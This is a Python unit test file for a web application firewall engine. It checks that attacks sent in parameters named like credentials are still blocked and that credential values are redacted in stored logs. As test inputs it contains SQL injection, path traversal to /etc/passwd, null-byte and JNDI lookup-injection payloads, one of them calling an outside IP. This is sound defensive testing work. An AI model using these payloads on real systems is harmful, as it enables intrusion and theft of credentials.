"""A parameter that is named like a credential is judged like any other, and its value is still not kept.

Until 0.0.2 the value of such a parameter was replaced before the rules saw the request. An attack is
sent in whichever parameter is weak, and that may well be the one called ``token`` or ``password``.
"""

import tempfile
import unittest
from pathlib import Path

from dynamic_immunity.engine import Engine
from dynamic_immunity.events import http_event, request_args, split_target, stored_view

HEADERS = {"Host": "shop.test", "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) Firefox/140.0", "Accept": "text/html"}
MARK = "zqxj9k"


def view(target, body=b"", content_type=None, method="GET"):
    headers = dict(HEADERS) if content_type is None else {**HEADERS, "Content-Type": content_type}
    return http_event(method, target, headers, body, "198.51.100.1").view


class RulesSeeTheValue(unittest.TestCase):
    def test_an_attack_in_such_a_parameter_is_refused(self):
        with tempfile.TemporaryDirectory() as home:
            engine = Engine(Path(home))
            try:
                attacks = {
                    "/search?token=1'+union+select+password+from+users--": "innate.srv.sqli",
                    "/files?api_key=../../../etc/passwd": "innate.srv.traversal",
                    "/login?username=admin&password='+or+1=1--": "innate.srv.sqli",
                    "/reset?reset_token=x%00.php": "innate.srv.null-byte",
                    "/api?secret=${jndi:ldap://203.0.113.1/a}": "innate.srv.lookup-injection",
                }
                for number, (target, rule) in enumerate(attacks.items()):
                    decision = engine.evaluate(http_event("GET", target, HEADERS, b"", f"203.0.113.{number + 1}"))
                    self.assertEqual(decision.action, "deny", target)
                    self.assertIn(rule, [reason.rule for reason in decision.reasons], target)
            finally:
                engine.store.close()

    def test_an_ordinary_credential_passes(self):
        with tempfile.TemporaryDirectory() as home:
            engine = Engine(Path(home))
            try:
                for number, target in enumerate(("/login?user=alice&password=P%40ss+w0rd%21", "/api/items?api_key=9f8e7d6c5b4a39281706",
                                                 "/callback?token=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.c2lnbmF0dXJl",
                                                 "/unsubscribe?secret=aGVsbG8rd29ybGQvPT0%3D")):
                    decision = engine.evaluate(http_event("GET", target, HEADERS, b"", f"203.0.113.{number + 1}"))
                    self.assertEqual((decision.action, decision.reasons), ("allow", []), target)
            finally:
                engine.store.close()

    def test_the_view_has_it_and_what_is_kept_has_not(self):
        seen = view(f"/login?user=alice&password={MARK}&next=/home")
        self.assertEqual((seen["query"], seen["target"]), (f"user=alice&password={MARK}&next=/home", f"/login?user=alice&password={MARK}&next=/home"))
        self.assertEqual(seen["args"], ["next=/home", f"password={MARK}", "user=alice"])
        kept = stored_view(seen)
        self.assertEqual((kept["query"], kept["target"]), ("user=alice&password=<redacted>&next=/home", "/login?user=alice&password=<redacted>&next=/home"))
        self.assertEqual(kept["args"], ["next=/home", "password=<redacted>", "user=alice"])
        self.assertFalse([key for key in kept if key.startswith("_")])
        self.assertEqual(list(kept), [key for key in seen if not key.startswith("_")])        # in the order the view has them

    def test_a_name_that_only_reads_like_one_once_it_is_decoded(self):
        # The parameters went by the name as normalized, the query by the name as sent: the value
        # was replaced in one and kept beside it in the other.
        for target in (f"/a?tok%2565n={MARK}", f"/a?\uff54\uff4f\uff4b\uff45\uff4e={MARK}", f"/a?pass%E2%80%8Bword={MARK}",
                       f"/a?x=1&PASS%57ORD={MARK}"):
            kept = stored_view(view(target))
            self.assertNotIn(MARK, str(kept), target)
            self.assertIn("=<redacted>", kept["query"], target)
        # A name is cut to 128 characters among the parameters and not in the query.
        for name in ("x" * 124 + "token", "x" * 124 + "tok%2565n", "x" * 300 + "password"):
            self.assertNotIn(MARK, str(stored_view(view(f"/a?{name}={MARK}"))), name[-12:])
            form = view("/a", f"{name}={MARK}".encode(), "application/x-www-form-urlencoded", "POST")
            self.assertNotIn(MARK, str(stored_view(form)["args"]), name[-12:])

    def test_a_request_with_nothing_to_hide_is_kept_as_it_is(self):
        seen = view("/search?q=red+shoes&page=2")
        self.assertNotIn("_kept", seen)
        self.assertEqual(stored_view(seen)["target"], "/search?q=red shoes&page=2")

    def test_wherever_the_parameter_is_sent(self):
        form = view("/login", f"user=alice&password={MARK}".encode(), "application/x-www-form-urlencoded", "POST")
        self.assertEqual((form["args"], stored_view(form)["args"]), ([f"password={MARK}", "user=alice"], ["password=<redacted>", "user=alice"]))
        self.assertNotIn(MARK, str(stored_view(form)))
        told = view("/login", ('{"user": "alice", "api_key": "%s"}' % MARK).encode(), "application/json", "POST")
        self.assertEqual((told["args"], stored_view(told)["args"]), ([f"api_key={MARK}", "user=alice"], ["api_key=<redacted>", "user=alice"]))
        self.assertNotIn(MARK, str(stored_view(told)))

    def test_request_args_either_way(self):
        self.assertEqual(request_args("token=abc123&q=1", "", ""), ["q=1", "token=abc123"])
        self.assertEqual(request_args("token=abc123&q=1", "", "", kept=True), ["q=1", "token=<redacted>"])
        self.assertEqual(request_args("TOKEN[]=%20Abc&csrf_token=1", "", "", kept=True), ["csrf_token=<redacted>", "token=<redacted>"])


class NothingOfItIsKept(unittest.TestCase):
    def test_not_in_the_store_and_not_in_any_file(self):
        with tempfile.TemporaryDirectory() as home:
            engine = Engine(Path(home))
            try:
                clock = [1_800_000_000.0]
                engine.clock = lambda: clock[0]
                # ordinary logins, often enough to be drawn for the sample of normal traffic
                for number in range(400):
                    clock[0] += 30
                    event = http_event("GET", f"/login?user=u{number % 7}&password={MARK}{number}", HEADERS, b"", f"198.51.100.{number % 7 + 1}")
                    decision = engine.evaluate(event)
                    engine.feedback(event.id, status=200)
                    self.assertEqual(decision.action, "allow")
                # and attacks that carry it, which are recorded in full
                for number, target in enumerate((f"/login?user=admin&password={MARK}'+or+1=1--", f"/files?api_key={MARK}/../../../etc/passwd",
                                                 f"/search?q=1'+union+select+1--&token={MARK}")):
                    event = http_event("GET", target, HEADERS, b"", f"203.0.113.{number + 1}")
                    self.assertEqual(engine.evaluate(event).action, "deny", target)
                form = http_event("POST", "/login", {**HEADERS, "Content-Type": "application/x-www-form-urlencoded"},
                                  f"user=admin'+or+1=1--&password={MARK}".encode(), "203.0.113.9")
                engine.evaluate(form)
                engine.sync_policy()
                self.assertGreater(engine.store.count_events(), 3)
                self.assertTrue(engine.store.corpus("server"))
            finally:
                engine.store.close()
            for path in Path(home).rglob("*"):
                if path.is_file():
                    self.assertNotIn(MARK.encode(), path.read_bytes(), path.name)


class TheTarget(unittest.TestCase):
    def test_a_target_with_any_scheme_is_read_for_its_path(self):
        self.assertEqual(split_target("ws://x/admin/config.json?a=1"), ("/admin/config.json", "a=1"))
        self.assertEqual(split_target("WSS://x:8443/.env"), ("/.env", ""))
        self.assertEqual(split_target("h2c+x-1.0://host"), ("/", ""))
        self.assertEqual(split_target("/a?u=ws://x/y"), ("/a", "u=ws://x/y"))
        self.assertEqual(split_target("foo:bar"), ("foo:bar", ""))
        self.assertEqual(split_target("x://["), ("x://[", ""))
        self.assertEqual(view("ws://x/admin/config.json")["path_clean"], "/admin/config.json")


if __name__ == "__main__":
    unittest.main()
